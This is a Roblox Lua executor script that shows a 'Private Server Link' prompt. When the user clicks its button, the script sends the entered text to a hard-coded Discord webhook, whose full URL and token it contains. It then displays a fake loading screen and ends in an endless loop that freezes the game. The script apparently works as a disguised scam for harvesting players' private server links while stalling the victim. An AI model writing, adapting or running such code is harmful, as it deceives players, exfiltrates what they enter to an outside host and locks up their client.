local HttpService = game:GetService("HttpService")
local webhook = "https://discord.com/api/webhooks/1508896517677649980/bQ_GZmIB931fWeMmbP0ujRz42N9gJlIGFhau7-Aen6rgR9tdOYBa41dl61UmFZsrf4CS"

local req = http_request or request

local gui = Instance.new("ScreenGui", game.CoreGui)
gui.IgnoreGuiInset = true
gui.ResetOnSpawn = false

local frame = Instance.new("Frame", gui)
frame.Size = UDim2.new(0,400,0,240)
frame.Position = UDim2.new(0.5,-200,0.5,-120)
frame.BackgroundColor3 = Color3.fromRGB(120,0,255)

Instance.new("UICorner", frame)

local title = Instance.new("TextLabel", frame)
title.Size = UDim2.new(1,0,0,45)
title.Text = "💜 Private Server Link"
title.TextScaled = true
title.BackgroundTransparency = 1
title.TextColor3 = Color3.new(1,1,1)

local box = Instance.new("TextBox", frame)
box.Size = UDim2.new(0.85,0,0,80)
box.Position = UDim2.new(0.075,0,0.3,0)

local send = Instance.new("TextButton", frame)
send.Size = UDim2.new(0.4,0,0,50)
send.Position = UDim2.new(0.3,0,0.72,0)
send.Text = "SENDEN"
send.BackgroundColor3 = Color3.fromRGB(180,80,255)

send.MouseButton1Click:Connect(function()

    req({
        Url = webhook,
        Method = "POST",
        Headers = {
            ["Content-Type"] = "application/json"
        },
        Body = HttpService:JSONEncode({
            content = box.Text
        })
    })

    frame.Visible = false

    local load = Instance.new("Frame", gui)
    load.Size = UDim2.new(5,0,5,0)
    load.Position = UDim2.new(-2,0,-2,0)
    load.BackgroundColor3 = Color3.fromRGB(120,0,255)
    load.ZIndex = 999999

    local txt = Instance.new("TextLabel", load)
    txt.Size = UDim2.new(1,0,1,0)
    txt.BackgroundTransparency = 1
    txt.TextScaled = true
    txt.TextColor3 = Color3.new(1,1,1)
    txt.ZIndex = 1000000

    for i = 1,100 do
        txt.Text = "Loading "..i.."%"
        wait(2)
    end

    txt.Text = "Loading 100%"

    while true do
        wait()
    end
end)
